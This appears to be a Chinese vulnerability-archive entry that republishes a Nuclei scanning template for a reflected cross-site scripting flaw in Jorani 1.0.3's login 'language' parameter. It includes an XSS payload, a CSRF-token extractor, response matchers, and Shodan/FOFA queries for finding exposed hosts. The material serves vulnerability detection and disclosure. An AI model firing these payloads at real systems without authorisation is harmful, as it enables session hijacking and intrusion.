---
title: 'jorani-benjamin-xss: Jorani v1.0.3-2014-2023 Benjamin BALET - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: jorani
product: Jorani
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jorani/jorani-benjamin-xss.yaml
biupoc_url: https://poc.biu.life/ti/82sGhN06G5hx5J__kVlt3bnh_P7yk-a27cwY8DYcaSMJbk5gQMDbN1AVCHY9NcvQCtU2Ijk0sw4edCXRhM-N91Y96YUO500JUsxCCsqewIN3n4AXGFW86zLIqEdHUsqI
references:
- https://www.exploit-db.com/exploits/51715
- https://www.nu11secur1ty.com/2023/08/jorani-v103-2014-2023-benjamin-balet.html
- https://github.com/advisories/GHSA-375f-cc53-h7vh
- https://scanrepeat.com/vulnerability-database/jorani-cross-site-scripting
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jorani/jorani-benjamin-xss.yaml
- https://s4e.io/tools/jorani-cross-site-scripting-scanner
- https://github.com/projectdiscovery/nuclei-templates/commits?after=3878eca031960583a4e4749e45ea441d74309f5e+34
---

# jorani-benjamin-xss: Jorani v1.0.3-2014-2023 Benjamin BALET - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/82sGhN06G5hx5J__kVlt3bnh_P7yk-a27cwY8DYcaSMJbk5gQMDbN1AVCHY9NcvQCtU2Ijk0sw4edCXRhM-N91Y96YUO500JUsxCCsqewIN3n4AXGFW86zLIqEdHUsqI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Jorani
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The value of the `language request` parameter is copied into a JavaScript string which is encapsulated in double quotation marks. The payload 75943";alert(1)//569 was submitted in the language parameter. This input was echoed unmodified in the application's response. The attacker can modify the token session and he can discover sensitive information for the server.

## PoC

```yaml
id: jorani-benjamin-xss

info:
  name: Jorani v1.0.3-2014-2023 Benjamin BALET - Cross-Site Scripting
  author: ritikchaddha
  severity: medium
  description: |
    The value of the `language request` parameter is copied into a JavaScript string which is encapsulated in double quotation marks. The payload 75943";alert(1)//569 was submitted in the language parameter. This input was echoed unmodified in the application's response. The attacker can modify the token session and he can discover sensitive information for the server.
  reference:
    - https://packetstormsecurity.com/files/174341/Jorani-1.0.3-Cross-Site-Scripting.html
  classification:
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.favicon.hash:-2032163853
    product: jorani
    vendor: jorani
    fofa-query: icon_hash=-2032163853
  tags: packetstorm,jorani,benjamin,xss,vuln

http:
  - raw:
      - |
        GET /session/login HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /session/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        csrf_test_jorani={{csrf}}&last_page=session%2Flogin&language=en-GBarh5l%22%3e%3cscript%3ealert(document.domain)%3c%2fscript%3ennois&login={{randstr}}&CipheredValue=

    host-redirects: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<script>alert(document.domain)</script>"
          - "_jorani"
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: csrf
        part: body
        group: 1
        regex:
          - 'name="csrf_test_jorani" value="([0-9a-z]+)"'
        internal: true
# digest: 4a0a0047304502205f369f18107d9c7170aa6f35fc789097a682267d535d788a9ad5d1a78b4532af022100fefcc890555251b4bbc9e6574c193c9de034b5f155e642acb7fa9a45f66d7cbf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jorani-benjamin-xss-jorani-v1-0-3-2014-2023-benjamin-balet-cross-site-scripting.yaml`](../../pocs/2025/2025_jorani-benjamin-xss-jorani-v1-0-3-2014-2023-benjamin-balet-cross-site-scripting.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/51715
- https://www.nu11secur1ty.com/2023/08/jorani-v103-2014-2023-benjamin-balet.html
- https://github.com/advisories/GHSA-375f-cc53-h7vh
- https://scanrepeat.com/vulnerability-database/jorani-cross-site-scripting
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jorani/jorani-benjamin-xss.yaml
- https://s4e.io/tools/jorani-cross-site-scripting-scanner
- https://github.com/projectdiscovery/nuclei-templates/commits?after=3878eca031960583a4e4749e45ea441d74309f5e+34
